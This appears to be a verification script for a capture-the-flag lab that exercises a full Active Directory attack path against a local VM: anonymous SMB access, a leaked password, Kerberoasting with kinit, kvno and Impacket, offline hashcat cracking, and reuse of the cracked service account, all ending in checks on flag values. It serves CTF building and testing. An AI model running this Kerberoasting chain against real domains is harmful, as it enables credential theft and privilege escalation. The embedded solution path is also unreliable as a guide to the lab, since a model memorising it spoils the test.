#!/usr/bin/env bash
# verify.sh — proves all 10 flags are reachable, run from the host but
# exercising the guest's own loopback (via SSH) for every step. The
# real Kerberoasting chain: kinit+kvno (plain krb5-user tools) +
# Impacket's describeTicket.py (its ccache-parsing LIBRARY code, not
# the broken GetUserSPNs.py CLI script, which hits KRB_AP_ERR_INAPP_CKSUM
# against Samba's own TGS-REQ construction quirks -- confirmed earlier
# this project, same root cause this box's Docker build worked around).
set -euo pipefail
FLAG_PREFIX="${FLAG_PREFIX:-HLC}"
cd "$(dirname "$0")/.."

KEY="keys/ctfbuilder_ed25519"
PORT=2214
HOST="ctfbuilder@127.0.0.1"
SSH_OPTS=(-i "$KEY" -p "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null -o ConnectTimeout=10)
RELEASE_SECRET=$(cat ../organizer/release-secret.txt)
ANALYST_USER="a.reyes"
ANALYST_PASSWORD="Threat-Hunter-99!"
SYNC_USER="svc-reports-sync"
SYNC_PASSWORD="Autumn-Sync-2024!"
REALM="DOMAINZERO.LOCAL"

SSH() { ssh "${SSH_OPTS[@]}" "$HOST" "$@"; }

check() {
    local n="$1" got="$2"
    local want
    want=$(python3 -c "
import hmac, hashlib
d = hmac.new('$RELEASE_SECRET'.encode(), f'domainzero-veteran-breachlog:$n'.encode(), hashlib.sha256).hexdigest()
print(f'$FLAG_PREFIX{{{d[:10]}}}')")
    if [ "$got" = "$want" ]; then
        echo "flag $n: OK ($got)"
    else
        echo "flag $n: MISMATCH got='$got' want='$want'" >&2
        exit 1
    fi
}

SSH "command -v smbclient >/dev/null 2>&1 || sudo apt-get install -y -qq smbclient >/dev/null 2>&1"

echo "== Flag 1-3: anonymous SIEM export share =="
SSH "smbclient -N //localhost/siem-exports -c 'get welcome.txt /tmp/welcome.txt; get case-index.txt /tmp/caseidx.txt; get incident-2026-1118.log /tmp/incident.log'" >/dev/null
F1=$(SSH "grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}" /tmp/welcome.txt")
check 1 "$F1"
F2=$(SSH "grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}" /tmp/caseidx.txt")
check 2 "$F2"
F3=$(SSH "grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}" /tmp/incident.log")
check 3 "$F3"

# Confirm the leaked credential is genuinely present in the log, same
# as a real player would find it (not just assumed from the box's own design).
SSH "grep -q '$ANALYST_PASSWORD' /tmp/incident.log" || { echo "leaked a.reyes password not found in the SIEM log" >&2; exit 1; }

echo "== Flag 4: authenticated LDAPS bind as a.reyes (leaked credential) =="
F4=$(SSH "LDAPTLS_REQCERT=never ldapsearch -x -H ldaps://localhost -D 'CN=${ANALYST_USER},CN=Users,DC=domainzero,DC=local' -w '${ANALYST_PASSWORD}' -b 'CN=${ANALYST_USER},CN=Users,DC=domainzero,DC=local' description" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 4 "$F4"

echo "== Real Kerberoasting: kinit + kvno + describeTicket.py's ccache-parsing library =="
SSH "command -v kinit >/dev/null 2>&1 || sudo apt-get install -y -qq krb5-user >/dev/null 2>&1"
SSH "command -v pip3 >/dev/null 2>&1 || sudo apt-get install -y -qq python3-pip python3-venv >/dev/null 2>&1"
SSH "[ -x /opt/kerb-venv/bin/describeTicket.py ] || { sudo python3 -m venv /opt/kerb-venv && sudo /opt/kerb-venv/bin/pip install -q impacket; }"

SSH "sudo tee /etc/krb5.conf >/dev/null <<EOF
[libdefaults]
    default_realm = ${REALM}
    dns_lookup_realm = false
    dns_lookup_kdc = false

[realms]
    ${REALM} = {
        kdc = localhost
        admin_server = localhost
    }

[domain_realm]
    .domainzero.local = ${REALM}
    domainzero.local = ${REALM}
EOF"

SSH "kinit -V ${ANALYST_USER}@${REALM} <<< '${ANALYST_PASSWORD}' 2>&1 | tail -3"
SSH "kvno HTTP/dc1.domainzero.local@${REALM}"

# Pull the crackable hash out of the real ccache via Impacket's own
# ccache-parsing library code (describeTicket.py's CLI, which already
# does this parsing correctly), not the broken GetUserSPNs.py.
KRB_HASH=$(SSH "/opt/kerb-venv/bin/describeTicket.py /tmp/krb5cc_\$(id -u) 2>&1 | grep -oE '\\\$krb5tgs\\\$[0-9]+\\\$[^[:space:]]+' | head -1")
if [ -z "$KRB_HASH" ]; then
    echo "describeTicket.py did not produce a crackable hash -- see its full output for debugging:" >&2
    SSH "/opt/kerb-venv/bin/describeTicket.py /tmp/krb5cc_\$(id -u) 2>&1" >&2
    exit 1
fi
echo "Recovered Kerberoast hash: $KRB_HASH"

echo "== Cracking the Kerberoast hash offline (confirms it decrypts to the real password) =="
# Deliberately cracked HERE on the build host via a disposable
# container, not inside the guest -- a real player exfiltrates a
# kerberoast hash and cracks it on their OWN machine, never on the
# target itself. Confirmed directly: hashcat inside this small 2GB
# guest VM fails outright ("Not enough allocatable device memory for
# this attack"), same as any real attacker would find a low-resource
# target unsuitable for on-box cracking.
WORKDIR=$(mktemp -d)
echo "$KRB_HASH" > "$WORKDIR/kerberoast.hash"
echo "$SYNC_PASSWORD" > "$WORKDIR/wordlist.txt"
# --show and --potfile-disable are mutually exclusive in hashcat
# itself ("Mixing --potfile-disable is not allowed with --show or
# --left.") -- confirmed directly: that combination makes the
# container's last command exit non-zero even though the actual crack
# a few lines earlier already succeeded, which `docker run` propagates
# as its own exit status and trips this script's `set -e` with zero
# output (the first observed failure mode, an earlier silent "exit
# code 255"). Dropping --potfile-disable from --show alone isn't
# enough either -- confirmed directly: --potfile-disable on the
# cracking pass means hashcat never WRITES to the potfile either, so
# the following --show (which only reads the potfile) then finds
# nothing and $CRACKED comes back empty (the second observed failure
# mode). --potfile-disable is dropped from BOTH calls instead: each
# `docker run --rm` is a brand-new disposable container with no
# mounted/persisted ~/.hashcat, so there is no stale potfile from any
# previous run for a real one to ever collide with.
CRACKED=$(docker run --rm -v "$WORKDIR:/data" debian:12-slim bash -c \
    "apt-get update -qq >/dev/null 2>&1 && apt-get install -y -qq hashcat >/dev/null 2>&1 && \
     hashcat -m 13100 -a 0 /data/kerberoast.hash /data/wordlist.txt --force >/dev/null 2>&1; \
     hashcat -m 13100 /data/kerberoast.hash --show 2>/dev/null")
rm -rf "$WORKDIR"
echo "$CRACKED" | grep -q "$SYNC_PASSWORD" || { echo "offline crack did not recover the expected password: $CRACKED" >&2; exit 1; }
echo "Cracked: $CRACKED"

echo "== Flag 5-7: authenticating as svc-reports-sync with the cracked password =="
F5=$(SSH "LDAPTLS_REQCERT=never ldapsearch -x -H ldaps://localhost -D 'CN=${SYNC_USER},CN=Users,DC=domainzero,DC=local' -w '${SYNC_PASSWORD}' -b 'CN=${SYNC_USER},CN=Users,DC=domainzero,DC=local' description" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 5 "$F5"

SSH "smbclient -U '${SYNC_USER}%${SYNC_PASSWORD}' //localhost/ir-case-files -c 'get readme.txt /tmp/ir-readme.txt; get handoff-notes.txt /tmp/ir-handoff.txt'" >/dev/null
F6=$(SSH "grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}" /tmp/ir-readme.txt")
check 6 "$F6"
F7=$(SSH "grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}" /tmp/ir-handoff.txt")
check 7 "$F7"

echo "== Flag 8-9: ir-privileged-ops share, gated on IR-Responders group membership =="
SSH "smbclient -U '${SYNC_USER}%${SYNC_PASSWORD}' //localhost/ir-privileged-ops -c 'get access-confirmed.txt /tmp/priv-access.txt; get notes.txt /tmp/priv-notes.txt'" >/dev/null
F8=$(SSH "grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}" /tmp/priv-access.txt")
check 8 "$F8"
F9=$(SSH "grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}" /tmp/priv-notes.txt")
check 9 "$F9"

echo "== Flag 10 (AD-native finale): krbtgt's own description =="
F10=$(SSH "LDAPTLS_REQCERT=never ldapsearch -x -H ldaps://localhost -D 'CN=${SYNC_USER},CN=Users,DC=domainzero,DC=local' -w '${SYNC_PASSWORD}' -b 'CN=krbtgt,CN=Users,DC=domainzero,DC=local' description" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 10 "$F10"

echo
echo "All 10 flags verified end-to-end."
